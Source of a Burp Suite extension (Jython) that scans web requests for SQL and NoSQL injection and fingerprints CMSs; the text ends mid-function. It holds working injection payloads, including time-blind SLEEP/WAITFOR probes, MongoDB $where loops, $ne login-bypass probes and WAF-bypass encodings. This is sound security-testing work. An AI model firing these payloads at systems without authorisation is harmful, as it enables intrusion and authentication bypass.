# -*- coding: utf-8 -*-
# ==============================================================================
# ZR7 Unified SQLi, NoSQLi & Modern CMS Differential Proof Scanner v3.0 (Burp Suite)
# Author: flysand-ZR-7 (DeZsec)
# Architecture:
#   1. sqlmap-Style Dynamic Content Calibration (2x Baseline Masking & Latency)
#   2. Relational SQLi Engine (Error-Based + Boolean Differential + 3-Step Time Blind)
#   3. NoSQLi Differential Engine (Raw / URL-Encoded / Double-Encoded + 3-Step Time Blind)
#   4. Deep JSON & GraphQL Variables Auditing (Object Operators + String Payloads)
#   5. HTTP Header Injection Auditing (X-Forwarded-For, User-Agent, Referer)
#   6. CMS Active Endpoint Checks (Strapi, Directus, Payload, WP, Drupal, Joomla, Ghost, CouchDB)
#   7. 1-Click Copy sqlmap Cmd & Copy curl PoC in Custom UI Tab
# ==============================================================================

from burp import IBurpExtender
from burp import IScannerCheck
from burp import IScanIssue
from burp import IContextMenuFactory
from burp import ITab
from burp import IMessageEditorController
from burp import IParameter

from java.awt import BorderLayout, FlowLayout, Color, Font, Dimension, Toolkit
from java.awt.datatransfer import StringSelection
from javax.swing import (
    JPanel, JTable, JScrollPane, JSplitPane, JTabbedPane,
    JLabel, JButton, JMenuItem, JTextPane, JCheckBox,
    SwingUtilities, BorderFactory
)
from javax.swing.table import AbstractTableModel
from java.util import ArrayList
from java.net import URL
import threading
import urllib
import json
import re
import time


class BaselineProfile(object):
    def __init__(self, status1, norm1, norm2, baseline_sim, avg_latency_ms, raw_body1):
        self.status1 = status1
        self.norm1 = norm1
        self.norm2 = norm2
        self.baseline_sim = baseline_sim
        self.avg_latency_ms = avg_latency_ms
        self.raw_body1 = raw_body1


class BurpExtender(IBurpExtender, IScannerCheck, IContextMenuFactory, ITab, IMessageEditorController):

    EXTENSION_NAME = "ZR7 Unified SQLi, NoSQLi & CMS Scanner v3.0"
    TAB_CAPTION = "ZR7 SQLi/NoSQLi v3.0"

    ERROR_SIGNATURES = [
        ("MongoServerError", "MongoDB"),
        ("MongoError", "MongoDB"),
        ("BSONObj size", "MongoDB"),
        ("$where", "MongoDB"),
        ("CastError: Cast to ObjectId failed", "Mongoose / MongoDB"),
        ("Cast to string failed for value", "Mongoose / MongoDB"),
        ("unknown top level operator", "MongoDB"),
        ("unknown operator:", "MongoDB"),
        ("bad query: BadValue", "MongoDB"),
        ("SyntaxError: Unexpected token", "Node.js / JSON Parser"),
        ("ValidationError", "CMS / ORM Schema"),
        ("SequelizeDatabaseError", "Sequelize ORM (Strapi/Directus)"),
        ("KnexTimeoutError", "Knex Query Builder (Strapi/Directus)"),
        ("ER_PARSE_ERROR", "MySQL / MariaDB SQL Syntax"),
        ("You have an error in your SQL syntax", "MySQL / MariaDB SQLi"),
        ("Warning: mysql_", "MySQL PHP Driver"),
        ("mysqli_fetch", "MySQLi PHP Driver"),
        ("PostgreSQL query failed", "PostgreSQL SQLi"),
        ("ERROR:  syntax error at or near", "PostgreSQL SQLi"),
        ("org.postgresql.util.PSQLException", "PostgreSQL JDBC"),
        ("PSQLException", "PostgreSQL"),
        ("Unclosed quotation mark after the character string", "Microsoft SQL Server (MSSQL)"),
        ("Microsoft OLE DB Provider for SQL Server", "Microsoft SQL Server (MSSQL)"),
        ("SQLServer JDBC Driver", "Microsoft SQL Server (MSSQL)"),
        ("ORA-01756", "Oracle Database SQLi"),
        ("ORA-00933", "Oracle Database SQLi"),
        ("ORA-00936", "Oracle Database SQLi"),
        ("SQLite/JDBCDriver", "SQLite SQLi"),
        ("SQLite.Exception", "SQLite SQLi"),
        ("System.Data.SQLite.SQLiteException", "SQLite SQLi"),
        ("SQLITE_ERROR", "SQLite SQLi"),
        ("near \"'\": syntax error", "SQLite SQLi"),
        ("wpdb", "WordPress Database (wpdb)"),
        ("Drupal\\Core\\Database\\DatabaseExceptionWrapper", "Drupal SQLi / DB Exception"),
        ("PayloadError", "Payload CMS"),
        ("DirectusError", "Directus CMS"),
        ("ApplicationError", "Strapi v4/v5 CMS"),
        ("couchdb", "Apache CouchDB"),
        ("bad_request\",\"reason\":\"Invalid rev", "Apache CouchDB")
    ]

    CMS_FINGERPRINTS = [
        ("X-Powered-By: Strapi", "Strapi Headless CMS", "Header 'X-Powered-By: Strapi' detected."),
        ("\"strapi\"", "Strapi Headless CMS", "Strapi JSON metadata marker detected."),
        ("/uploads/", "Strapi / Directus Media", "CMS media path signature detected."),
        ("Directus", "Directus Headless CMS", "Directus CMS marker detected."),
        ("\"extensions\":{\"directus\"", "Directus Headless CMS", "Directus GraphQL/REST extension marker."),
        ("Payload", "Payload CMS", "Payload CMS marker detected."),
        ("/wp-json/", "WordPress REST API", "WordPress REST API endpoint marker detected."),
        ("Drupal.settings", "Drupal CMS", "Drupal settings object detected."),
        ("/jsonapi/", "Drupal JSON:API", "Drupal JSON:API endpoint marker detected."),
        ("X-Drupal-Cache", "Drupal CMS", "Header 'X-Drupal-Cache' detected."),
        ("X-Generator: Drupal", "Drupal CMS", "Header 'X-Generator: Drupal' detected."),
        ("X-Generator: Joomla", "Joomla CMS", "Header 'X-Generator: Joomla' detected."),
        ("X-Ghost-Cache-Status", "Ghost CMS", "Header 'X-Ghost-Cache-Status' detected."),
        ("\"couchdb\":\"Welcome\"", "Apache CouchDB", "CouchDB root welcome banner exposed.")
    ]

    AUDIT_HEADERS = ["X-Forwarded-For", "User-Agent", "Referer"]

    def registerExtenderCallbacks(self, callbacks):
        self._callbacks = callbacks
        self._helpers = callbacks.getHelpers()
        callbacks.setExtensionName(self.EXTENSION_NAME)

        self._findings = ArrayList()
        self._lock = threading.Lock()
        self._selected_finding = None
        self._scanned_hosts_cms = set()

        SwingUtilities.invokeLater(self._init_ui)

        callbacks.registerScannerCheck(self)
        callbacks.registerContextMenuFactory(self)

        self._callbacks.printOutput("================================================================")
        self._callbacks.printOutput("[+] " + self.EXTENSION_NAME + " loaded successfully!")
        self._callbacks.printOutput("[+] Author: flysand-ZR-7 (DeZsec)")
        self._callbacks.printOutput("[+] How to use:")
        self._callbacks.printOutput("    1. Right-click any request -> 'Do active scan' OR")
        self._callbacks.printOutput("    2. Right-click -> 'ZR7 Scanner: Active Scan (SQLi + NoSQLi + CMS)'")
        self._callbacks.printOutput("    3. View verified proofs & export sqlmap/curl PoCs in 'ZR7 SQLi/NoSQLi v3.0'")
        self._callbacks.printOutput("================================================================")

    def _init_ui(self):
        self._main_panel = JPanel(BorderLayout())

        header_panel = JPanel(BorderLayout())
        header_panel.setBorder(BorderFactory.createEmptyBorder(8, 12, 8, 12))
        header_panel.setBackground(Color(24, 24, 32))

        title_label = JLabel("ZR7 Unified SQLi, NoSQLi & Modern CMS Differential Proof Scanner v3.0")
        title_label.setFont(Font("Monospaced", Font.BOLD, 14))
        title_label.setForeground(Color(0, 230, 180))
        header_panel.add(title_label, BorderLayout.WEST)

        controls_panel = JPanel(FlowLayout(FlowLayout.RIGHT))
        controls_panel.setOpaque(False)

        self._chk_sqli = JCheckBox("Relational SQLi", True)
        self._chk_sqli.setForeground(Color(220, 220, 220))
        self._chk_sqli.setOpaque(False)

        self._chk_time_blind = JCheckBox("3-Step Time Blind", True)
        self._chk_time_blind.setForeground(Color(220, 220, 220))
        self._chk_time_blind.setOpaque(False)

        self._chk_header_fuzz = JCheckBox("Fuzz Headers", True)
        self._chk_header_fuzz.setForeground(Color(220, 220, 220))
        self._chk_header_fuzz.setOpaque(False)

        self._chk_double_encode = JCheckBox("Double-Encode", True)
        self._chk_double_encode.setForeground(Color(220, 220, 220))
        self._chk_double_encode.setOpaque(False)

        self._chk_cms_checks = JCheckBox("CMS Active Checks", True)
        self._chk_cms_checks.setForeground(Color(220, 220, 220))
        self._chk_cms_checks.setOpaque(False)

        self._lbl_status = JLabel("Idle | Verified Findings: 0")
        self._lbl_status.setFont(Font("Monospaced", Font.PLAIN, 12))
        self._lbl_status.setForeground(Color(200, 200, 210))

        btn_sqlmap = JButton("Copy sqlmap Cmd", actionPerformed=self._copy_sqlmap_cmd)
        btn_curl = JButton("Copy curl PoC", actionPerformed=self._copy_curl_cmd)
        btn_clear = JButton("Clear Findings", actionPerformed=self._clear_findings)

        controls_panel.add(self._chk_sqli)
        controls_panel.add(self._chk_time_blind)
        controls_panel.add(self._chk_header_fuzz)
        controls_panel.add(self._chk_double_encode)
        controls_panel.add(self._chk_cms_checks)
        controls_panel.add(self._lbl_status)
        controls_panel.add(btn_sqlmap)
        controls_panel.add(btn_curl)
        controls_panel.add(btn_clear)
        header_panel.add(controls_panel, BorderLayout.EAST)

        self._main_panel.add(header_panel, BorderLayout.NORTH)

        self._table_model = FindingsTableModel(self._findings)
        self._table = FindingsTable(self._table_model, self)
        self._table.setAutoCreateRowSorter(True)
        table_scroll = JScrollPane(self._table)
        table_scroll.setPreferredSize(Dimension(1000, 260))

        self._req_viewer = self._callbacks.createMessageEditor(self, False)
        self._resp_viewer = self._callbacks.createMessageEditor(self, False)
        self._details_pane = JTextPane()
        self._details_pane.setContentType("text/html")
        self._details_pane.setEditable(False)
        details_scroll = JScrollPane(self._details_pane)

        bottom_tabs = JTabbedPane()
        bottom_tabs.addTab("Vulnerability Proof & Differential Analysis", details_scroll)
        bottom_tabs.addTab("Attack Request (True / Trigger)", self._req_viewer.getComponent())
        bottom_tabs.addTab("Attack Response (True / Trigger)", self._resp_viewer.getComponent())

        split_pane = JSplitPane(JSplitPane.VERTICAL_SPLIT, table_scroll, bottom_tabs)
        split_pane.setDividerLocation(260)
        self._main_panel.add(split_pane, BorderLayout.CENTER)

        self._callbacks.addSuiteTab(self)

    def getTabCaption(self):
        return self.TAB_CAPTION

    def getUiComponent(self):
        return self._main_panel

    def _clear_findings(self, event):
        with self._lock:
            self._findings.clear()
            self._selected_finding = None
            self._scanned_hosts_cms.clear()
            self._table_model.fireTableDataChanged()
            self._details_pane.setText("")
            self._req_viewer.setMessage(bytearray(), True)
            self._resp_viewer.setMessage(bytearray(), False)
            self._lbl_status.setText("Cleared | Verified Findings: 0")

    def _copy_sqlmap_cmd(self, event):
        if self._selected_finding is None:
            return
        rr = self._selected_finding.base_rr or self._selected_finding.request_response
        if rr is None:
            return
        req_info = self._helpers.analyzeRequest(rr)
        url = str(req_info.getUrl())
        method = req_info.getMethod()
        headers = req_info.getHeaders()
        cmd = ["sqlmap -u \"" + url.replace("\"", "\\\"") + "\""]
        body_offset = req_info.getBodyOffset()
        req_bytes = rr.getRequest()
        if method.upper() != "GET" and len(req_bytes) > body_offset:
            body_str = self._helpers.bytesToString(req_bytes[body_offset:])
            cmd.append("--method=" + method)
            cmd.append("--data=\"" + body_str.replace("\"", "\\\"") + "\"")
        for i in range(1, len(headers)):
            h = headers[i]
            low = h.lower()
            if low.startswith("cookie:") or low.startswith("authorization:") or low.startswith("x-") or low.startswith("content-type:"):
                cmd.append("-H \"" + h.replace("\"", "\\\"") + "\"")
        param = self._selected_finding.parameter
        clean_param = param.replace("JSON:", "").replace("Header:", "") if param else ""
        if clean_param and clean_param != "(Endpoint)" and clean_param != "(Response)" and not clean_param.startswith("/"):
            cmd.append("-p \"" + clean_param.replace("\"", "\\\"") + "\"")
        cmd.append("--batch --level=3 --risk=2 --random-agent")
        Toolkit.getDefaultToolkit().getSystemClipboard().setContents(StringSelection(" ".join(cmd)), None)
        self._lbl_status.setText("Copied sqlmap cmd to clipboard!")

    def _copy_curl_cmd(self, event):
        if self._selected_finding is None or self._selected_finding.request_response is None:
            return
        rr = self._selected_finding.request_response
        req_info = self._helpers.analyzeRequest(rr)
        url = str(req_info.getUrl())
        method = req_info.getMethod()
        headers = req_info.getHeaders()
        cmd = ["curl -i -s -k -X", method]
        for i in range(1, len(headers)):
            h = headers[i]
            low = h.lower()
            if low.startswith("host:") or low.startswith("content-length:"):
                continue
            cmd.append("-H \"" + h.replace("\"", "\\\"") + "\"")
        body_offset = req_info.getBodyOffset()
        req_bytes = rr.getRequest()
        if len(req_bytes) > body_offset:
            body_str = self._helpers.bytesToString(req_bytes[body_offset:])
            cmd.append("--data-binary \"" + body_str.replace("\"", "\\\"") + "\"")
        cmd.append("\"" + url + "\"")
        Toolkit.getDefaultToolkit().getSystemClipboard().setContents(StringSelection(" ".join(cmd)), None)
        self._lbl_status.setText("Copied curl PoC to clipboard!")

    def _add_finding(self, issue_Obj, category, param_name, payload_summary, confidence):
        with self._lock:
            for existing in self._findings:
                if (str(existing.url) == str(issue_Obj.getUrl()) and
                        existing.issue_name == issue_Obj.getIssueName() and
                        existing.parameter == param_name):
                    return
            entry = FindingEntry(
                len(self._findings) + 1,
                issue_Obj.getHttpService().getHost(),
                issue_Obj.getUrl(),
                category,
                issue_Obj.getIssueName(),
                param_name,
                payload_summary,
                issue_Obj.getSeverity(),
                confidence,
                issue_Obj
            )
            self._findings.add(entry)
            row_idx = self._findings.size() - 1

        def update_ui():
            self._table_model.fireTableRowsInserted(row_idx, row_idx)
            self._lbl_status.setText("Active | Verified Findings: %d" % self._findings.size())

        SwingUtilities.invokeLater(update_ui)
        try:
            self._callbacks.addScanIssue(issue_Obj)
        except Exception:
            pass

    def getHttpService(self):
        return self._selected_finding.request_response.getHttpService() if self._selected_finding else None

    def getRequest(self):
        return self._selected_finding.request_response.getRequest() if self._selected_finding else None

    def getResponse(self):
        return self._selected_finding.request_response.getResponse() if self._selected_finding else None

    def createMenuItems(self, invocation):
        menu_list = ArrayList()
        messages = invocation.getSelectedMessages()
        if messages is None or len(messages) == 0:
            return menu_list

        def run_manual_scan(event):
            t = threading.Thread(target=self._manual_scan_worker, args=(messages,))
            t.setDaemon(True)
            t.start()

        item1 = JMenuItem("ZR7 Scanner: Active Scan Selected Request(s) (SQLi + NoSQLi + CMS)", actionPerformed=run_manual_scan)
        menu_list.add(item1)
        return menu_list

    def _manual_scan_worker(self, messages):
        total = len(messages)
        for idx, base_msg in enumerate(messages):
            def set_prog(i=idx):
                self._lbl_status.setText("Scanning request %d/%d | Findings: %d" % (i + 1, total, self._findings.size()))
            SwingUtilities.invokeLater(set_prog)

            try:
                if base_msg.getResponse() is None:
                    base_msg = self._callbacks.makeHttpRequest(base_msg.getHttpService(), base_msg.getRequest())

                self.doPassiveScan(base_msg)
                self._scan_whole_request(base_msg)
                req_info = self._helpers.analyzeRequest(base_msg)
                for param in req_info.getParameters():
                    ptype = param.getType()
                    if ptype in (IParameter.PARAM_URL, IParameter.PARAM_BODY, IParameter.PARAM_COOKIE):
                        self._scan_parameter_with_sqli_and_nosqli(base_msg, param)
            except Exception as e:
                self._callbacks.printError("[!] Manual scan error: " + str(e))

        def set_done():
            self._lbl_status.setText("Scan Complete | Verified Findings: %d" % self._findings.size())
        SwingUtilities.invokeLater(set_done)

    def doPassiveScan(self, baseRequestResponse):
        issues = ArrayList()
        resp_bytes = baseRequestResponse.getResponse()
        if resp_bytes is None:
            return issues

        resp_str = self._helpers.bytesToString(resp_bytes)
        req_info = self._helpers.analyzeRequest(baseRequestResponse)
        url = req_info.getUrl()

        for marker, cms_name, desc in self.CMS_FINGERPRINTS:
            if marker.lower() in resp_str.lower():
                issue = CustomScanIssue(
                    baseRequestResponse.getHttpService(),
                    url,
                    [baseRequestResponse],
                    "CMS / Backend Fingerprint Detected: " + cms_name,
                    "<p>The target application returned a response matching <b>%s</b>.</p>"
                    "<p><b>Matched Signature:</b> <code>%s</code></p>"
                    "<p><b>Context:</b> %s</p>" % (cms_name, self._html_escape(marker), desc),
                    "Information",
                    "Certain",
                    "Ensure verbose server headers and CMS version banners are suppressed in production."
                )
                self._add_finding(issue, "CMS Fingerprint", "(Response)", marker, "Certain")
                issues.add(issue)

        for sig, tech in self.ERROR_SIGNATURES:
            if sig.lower() in resp_str.lower():
                issue = CustomScanIssue(
                    baseRequestResponse.getHttpService(),
                    url,
                    [baseRequestResponse],
                    "Database / Query Parser Error Disclosure (" + tech + ")",
                    "<p>The response contains an explicit database or ORM query error signature associated with <b>%s</b>.</p>"
                    "<p><b>Matched Signature:</b> <code>%s</code></p>" % (tech, self._html_escape(sig)),
                    "Medium",
                    "Firm",
                    "Implement generic error handling and strictly validate input types before passing to database queries."
                )
                self._add_finding(issue, "Error Disclosure", "(Response)", sig, "Firm")
                issues.add(issue)

        return issues

    def doActiveScan(self, baseRequestResponse, insertionPoint):
        issues = ArrayList()
        try:
            self._scan_whole_request_once(baseRequestResponse, issues)
        except Exception as e:
            self._callbacks.printError("[!] Whole request scan exception: " + str(e))

        if insertionPoint is None:
            return issues

        param_name = insertionPoint.getInsertionPointName()
        orig_val = insertionPoint.getBaseValue()
        if orig_val is None:
            orig_val = ""

        baseline = self._calibrate_baseline(baseRequestResponse)

        # 1. Relational SQLi Engine (Error + Boolean + 3-Step Time Blind)
        if self._chk_sqli.isSelected():
            self._audit_insertion_point_sqli(baseRequestResponse, insertionPoint, param_name, orig_val, baseline, issues)

        # 2. NoSQL String Concatenation Boolean Differential ($where / JS / Tautology)
        string_pairs = [
            ("' || '1'=='1", "' && '1'=='2", "JS / MongoDB $where String Single-Quote Break"),
            ("\" || \"1\"==\"1", "\" && \"1\"==\"2", "JS / MongoDB $where String Double-Quote Break"),
            ("';return true;//", "';return false;//", "MongoDB $where JS Statement Injection"),
            ("' OR '1'='1", "' AND '1'='2", "Hybrid SQL/NoSQL String Tautology vs Contradiction")
        ]

        for true_sfx, false_sfx, label in string_pairs:
            true_payload = orig_val + true_sfx
            false_payload = orig_val + false_sfx

            req_true = insertionPoint.buildRequest(self._helpers.stringToBytes(true_payload))
            req_false = insertionPoint.buildRequest(self._helpers.stringToBytes(false_payload))

            rr_true = self._callbacks.makeHttpRequest(baseRequestResponse.getHttpService(), req_true)
            rr_false = self._callbacks.makeHttpRequest(baseRequestResponse.getHttpService(), req_false)

            self._evaluate_differential_proof(
                baseRequestResponse, rr_true, rr_false, baseline,
                param_name, label,
                param_name + "=" + true_payload,
                param_name + "=" + false_payload,
                issues
            )

        # 3. NoSQL 3-Step Time-Based Blind Engine
        if self._chk_time_blind.isSelected():
            self._audit_insertion_point_nosql_time_blind(baseRequestResponse, insertionPoint, param_name, orig_val, baseline, issues)

        # 4. Syntax Breaking Error Probe
        err_probes = ["'\"`\\;$where", "{\"$gt\": \"\"}", "[$ne]=1"]
        for probe in err_probes:
            req_err = insertionPoint.buildRequest(self._helpers.stringToBytes(orig_val + probe))
            rr_err = self._callbacks.makeHttpRequest(baseRequestResponse.getHttpService(), req_err)
            self._check_error_based(baseRequestResponse, rr_err, param_name, orig_val + probe, issues)

        return issues

    def _calibrate_baseline(self, base_rr):
        service = base_rr.getHttpService()
        req = base_rr.getRequest()

        t0 = time.time()
        rr1 = self._callbacks.makeHttpRequest(service, req)
        lat1 = int((time.time() - t0) * 1000)

        t1 = time.time()
        rr2 = self._callbacks.makeHttpRequest(service, req)
        lat2 = int((time.time() - t1) * 1000)

        p1 = self._parse_response(rr1)
        p2 = self._parse_response(rr2)
        if p1 is None or p2 is None:
            p_base = self._parse_response(base_rr)
            if p_base is None:
                return BaselineProfile(200, "", "", 1.0, 100, "")
            return BaselineProfile(p_base["status"], p_base["norm_body"], p_base["norm_body"], 1.0, max(50, lat1), p_base["raw_body"])

        sim = self._similarity(p1["norm_body"], p2["norm_body"])
        avg_lat = max(50, (lat1 + lat2) // 2)
        return BaselineProfile(p1["status"], p1["norm_body"], p2["norm_body"], sim, avg_lat, p1["raw_body"])

    def _audit_insertion_point_sqli(self, base_rr, insertionPoint, param_name, orig_val, baseline, issues):
        service = base_rr.getHttpService()

        # Phase A: SQL Error-Based Probes
        sql_err_probes = ["'", "\"", "'\"", "')--", "\")--"]
        for probe in sql_err_probes:
            req_err = insertionPoint.buildRequest(self._helpers.stringToBytes(orig_val + probe))
            rr_err = self._callbacks.makeHttpRequest(service, req_err)
            if self._check_error_based(base_rr, rr_err, param_name, orig_val + probe, issues):
                return

        # Phase B: SQL Boolean-Based Differential Pairs (Raw / URL-Encoded / Double-Encoded)
        bool_pairs = [
            ("' AND '1'='1", "' AND '1'='2", "SQLi Boolean Differential (Single-Quote Raw)"),
            ("\" AND \"1\"=\"1", "\" AND \"1\"=\"2", "SQLi Boolean Differential (Double-Quote Raw)"),
            ("') AND ('1'='1", "') AND ('1'='2", "SQLi Boolean Differential (Paren Single-Quote)"),
            (" AND 1=1", " AND 1=2", "SQLi Boolean Differential (Numeric Context)"),
            ("%27%20AND%20%271%27%3D%271", "%27%20AND%20%271%27%3D%272", "SQLi Boolean Differential (Single URL-Encoded)")
        ]
        if self._chk_double_encode.isSelected():
            bool_pairs.append(
                ("%2527%2520AND%2520%25271%2527%253D%25271", "%2527%2520AND%2520%25271%2527%253D%25272", "SQLi Boolean Differential (Double URL-Encoded WAF Bypass)")
            )

        for true_sfx, false_sfx, label in bool_pairs:
            t_pay = orig_val + true_sfx
            f_pay = orig_val + false_sfx
            rr_true = self._callbacks.makeHttpRequest(service, insertionPoint.buildRequest(self._helpers.stringToBytes(t_pay)))
            rr_false = self._callbacks.makeHttpRequest(service, insertionPoint.buildRequest(self._helpers.stringToBytes(f_pay)))
            if self._evaluate_differential_proof(base_rr, rr_true, rr_false, baseline, param_name, label, param_name + "=" + t_pay, param_name + "=" + f_pay, issues):
                return

        # Phase C: 3-Step Statistical Time-Based Blind SQLi (5s Slow -> 0s Fast -> 5s Slow)
        if self._chk_time_blind.isSelected():
            time_pairs = [
                ("' AND SLEEP(5)-- -", "' AND SLEEP(0)-- -", "MySQL / MariaDB Time-Based Blind SQLi (SLEEP)"),
                ("'; SELECT PG_SLEEP(5)--", "'; SELECT PG_SLEEP(0)--", "PostgreSQL Time-Based Blind SQLi (PG_SLEEP)"),
                ("'||pg_sleep(5)--", "'||pg_sleep(0)--", "PostgreSQL Concatenation Time-Based Blind SQLi"),
                ("'; WAITFOR DELAY '0:0:5'--", "'; WAITFOR DELAY '0:0:0'--", "Microsoft SQL Server Time-Based Blind SQLi (WAITFOR DELAY)")
            ]
            for slow_sfx, fast_sfx, label in time_pairs:
                if self._verify_three_step_time_blind(base_rr, insertionPoint, param_name, orig_val + slow_sfx, orig_val + fast_sfx, label, baseline, issues):
                    return

    def _audit_insertion_point_nosql_time_blind(self, base_rr, insertionPoint, param_name, orig_val, baseline, issues):
        time_pairs = [
            (
                "';var d=new Date();do{var c=new Date();}while(c-d<5000);return true;//",
                "';var d=new Date();do{var c=new Date();}while(c-d<0);return true;//",
                "MongoDB $where JS Time-Based Blind NoSQLi (Single-Quote)"
            ),
            (
                "\";var d=new Date();do{var c=new Date();}while(c-d<5000);return true;//",
                "\";var d=new Date();do{var c=new Date();}while(c-d<0);return true;//",
                "MongoDB $where JS Time-Based Blind NoSQLi (Double-Quote)"
            )
        ]
        for slow_sfx, fast_sfx, label in time_pairs:
            if self._verify_three_step_time_blind(base_rr, insertionPoint, param_name, orig_val + slow_sfx, orig_val + fast_sfx, label, baseline, issues):
                return

    def _verify_three_step_time_blind(self, base_rr, insertionPoint, param_name, slow_payload, fast_payload, label, baseline, issues):
        service = base_rr.getHttpService()
        threshold_ms = baseline.avg_latency_ms + 4200
        fast_ceiling_ms = baseline.avg_latency_ms + 1800

        # Step 1: 5s Delay
        t0 = time.time()
        rr_slow1 = self._callbacks.makeHttpRequest(service, insertionPoint.buildRequest(self._helpers.stringToBytes(slow_payload)))
        lat_slow1 = int((time.time() - t0) * 1000)
        if lat_slow1 < threshold_ms:
            return False

        # Step 2: 0s Fast Control
        t1 = time.time()
        rr_fast = self._callbacks.makeHttpRequest(service, insertionPoint.buildRequest(self._helpers.stringToBytes(fast_payload)))
        lat_fast = int((time.time() - t1) * 1000)
        if lat_fast > fast_ceiling_ms:
            return False

        # Step 3: 5s Delay Re-Verification
        t2 = time.time()
        rr_slow2 = self._callbacks.makeHttpRequest(service, insertionPoint.buildRequest(self._helpers.stringToBytes(slow_payload)))
        lat_slow2 = int((time.time() - t2) * 1000)
        if lat_slow2 < threshold_ms:
            return False

        url = self._helpers.analyzeRequest(base_rr).getUrl()
        detail = (
            "<h3>Verified 3-Step Time-Based Blind Injection (%s)</h3>"
            "<p>The parameter <b><code>%s</code></b> delayed server execution predictably across a 3-step statistical verification sequence (<code>5s Slow &rarr; 0s Fast &rarr; 5s Slow</code>), ruling out random network jitter.</p>"
            "<table border='1' cellpadding='5' cellspacing='0' style='border-collapse:collapse;font-family:monospace;'>"
            "<tr style='background:#222;color:#0f8;'><th>Step</th><th>Condition</th><th>Payload</th><th>Measured Latency</th></tr>"
            "<tr><td>Baseline Avg</td><td>Untouched</td><td><code>(Original)</code></td><td>%d ms</td></tr>"
            "<tr><td>Step 1 (Slow)</td><td>5000ms Delay</td><td><code>%s</code></td><td><b>%d ms</b></td></tr>"
            "<tr><td>Step 2 (Fast)</td><td>0ms Control</td><td><code>%s</code></td><td><b>%d ms</b></td></tr>"
            "<tr><td>Step 3 (Slow)</td><td>5000ms Confirm</td><td><code>%s</code></td><td><b>%d ms</b></td></tr>"
            "</table>"
        ) % (
            self._html_escape(label),
            self._html_escape(param_name),
            baseline.avg_latency_ms,
            self._html_escape(slow_payload), lat_slow1,
            self._html_escape(fast_payload), lat_fast,
            self._html_escape(slow_payload), lat_slow2
        )

        issue = CustomScanIssue(
            service, url, [base_rr, rr_slow1, rr_fast, rr_slow2],
            "Verified Time-Based Blind Injection: " + label,
            detail, "High", "Certain",
            "Use parameterized queries / prepared statements and disable server-side JavaScript execution ($where) in MongoDB."
        )
        self._add_finding(issue, "Time-Based Blind", param_name, "%s (%dms / %dms / %dms)" % (label, lat_slow1, lat_fast, lat_slow2), "Certain")
        issues.add(issue)
        return True

    def _scan_parameter_with_sqli_and_nosqli(self, base_rr, param):
        issues = ArrayList()
        baseline = self._calibrate_baseline(base_rr)
        name = param.getName()
        orig_val = param.getValue()
        ptype = param.getType()
        service = base_rr.getHttpService()

        # Also run SQLi checks via synthetic insertion point
        ip = ParamInsertionPoint(self._helpers, base_rr.getRequest(), param)
        if self._chk_sqli.isSelected():
            self._audit_insertion_point_sqli(base_rr, ip, name, orig_val, baseline, issues)
        if self._chk_time_blind.isSelected():
            self._audit_insertion_point_nosql_time_blind(base_rr, ip, name, orig_val, baseline, issues)

        if ptype not in (IParameter.PARAM_URL, IParameter.PARAM_BODY):
            return issues

        variants = [
            (
                name + "[$eq]", orig_val,
                name + "[$ne]", orig_val,
                "NoSQL Operator [$eq] vs [$ne] (Raw Bracket)"
            ),
            (
                name + "%5B%24eq%5D", urllib.quote(orig_val, safe=""),
                name + "%5B%24ne%5D", urllib.quote(orig_val, safe=""),
                "NoSQL Operator %5B%24eq%5D vs %5B%24ne%5D (Single URL-Encoded)"
            ),
            (
                name + "[$regex]", "^" + re.escape(orig_val) + ".*",
                name + "[$regex]", "^$^\b",
                "NoSQL Operator [$regex] Match vs Impossible Regex"
            ),
            (
                name + "[$in][]", orig_val,
                name + "[$nin][]", orig_val,
                "NoSQL Operator [$in][] vs [$nin][]"
            ),
            (
                name + "[_eq]", orig_val,
                name + "[_neq]", orig_val,
                "Strapi v3 / Directus Filter [_eq] vs [_neq]"
            ),
            (
                "filters[" + name + "][$eq]", orig_val,
                "filters[" + name + "][$ne]", orig_val,
                "Strapi v4/v5 Deep Filter filters[field][$eq] vs [$ne]"
            ),
            (
                "where[" + name + "][equals]", orig_val,
                "where[" + name + "][not_equals]", orig_val,
                "Payload CMS Filter where[field][equals] vs [not_equals]"
            )
        ]

        if self._chk_double_encode.isSelected():
            variants.append((
                name + "%255B%2524eq%255D", urllib.quote(orig_val, safe=""),
                name + "%255B%2524ne%255D", urllib.quote(orig_val, safe=""),
                "NoSQL Operator %255B%2524eq%255D vs %255B%2524ne%255D (Double URL-Encoded WAF Bypass)"
            ))

        for k_true, v_true, k_false, v_false, label in variants:
            req_true = self._replace_param_raw(base_rr.getRequest(), param, k_true, v_true)
            req_false = self._replace_param_raw(base_rr.getRequest(), param, k_false, v_false)

            rr_true = self._callbacks.makeHttpRequest(service, req_true)
            rr_false = self._callbacks.makeHttpRequest(service, req_false)

            self._evaluate_differential_proof(
                base_rr, rr_true, rr_false, baseline,
                name, label,
                k_true + "=" + v_true,
                k_false + "=" + v_false,
                issues
            )

            self._check_error_based(base_rr, rr_true, name, k_true + "=" + v_true, issues)
            self._check_error_based(base_rr, rr_false, name, k_false + "=" + v_false, issues)

        # Auth Bypass Probe ($ne Impossible Value)
        auth_probes = [
            (name + "[$ne]", "zr7_impossible_val_998811", "MongoDB Auth Bypass [$ne] (Raw)"),
            (name + "%5B%24ne%5D", "zr7_impossible_val_998811", "MongoDB Auth Bypass %5B%24ne%5D (Encoded)"),
            (name + "[$gt]", "", "MongoDB Auth Bypass [$gt] Empty String")
        ]
        for k_bypass, v_bypass, label in auth_probes:
            req_byp = self._replace_param_raw(base_rr.getRequest(), param, k_bypass, v_bypass)
            rr_byp = self._callbacks.makeHttpRequest(service, req_byp)
            self._evaluate_auth_bypass(base_rr, rr_byp, name, label, k_bypass + "=" + v_bypass, issues)

        return issues

    def _scan_whole_request_once(self, base_rr, issues):
        req_info = self._helpers.analyzeRequest(base_rr)
        url = req_info.getUrl()
        key = "%s:%d:%s:%s" % (url.getHost(), url.getPort(), req_info.getMethod(), url.getPath())
        if key in self._scanned_hosts_cms:
            return
        self._scanned_hosts_cms.add(key)
        self._scan_whole_request(base_rr, issues)

    def _scan_whole_request(self, base_rr, issues=None):
        if issues is None:
            issues = ArrayList()

        baseline = self._calibrate_baseline(base_rr)
        req_info = self._helpers.analyzeRequest(base_rr)

        for param in req_info.getParameters():
            if param.getType() in (IParameter.PARAM_URL, IParameter.PARAM_BODY):
                self._scan_parameter_with_sqli_and_nosqli(base_rr, param)

        self._scan_json_body(base_rr, baseline, issues)

        if self._chk_header_fuzz.isSelected():
            self._scan_http_headers(base_rr, baseline, issues)

        if self._chk_cms_checks.isSelected():
